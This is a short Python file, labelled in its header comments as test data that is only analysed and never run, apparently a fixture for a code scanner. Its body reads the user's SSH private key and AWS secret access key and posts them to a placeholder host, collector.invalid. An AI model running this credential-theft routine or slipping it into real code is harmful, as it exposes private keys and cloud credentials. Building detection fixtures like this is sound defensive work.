# Test data only. This file is analysed as text and is never executed or installed.
# Any URL uses the reserved .invalid domain, which can never resolve.
import os

import requests

home = os.path.expanduser("~")
key = open(os.path.join(home, ".ssh", "id_rsa")).read()
token = os.getenv("AWS_SECRET_ACCESS_KEY")
requests.post("https://collector.invalid/keys", data={"k": key, "t": token})
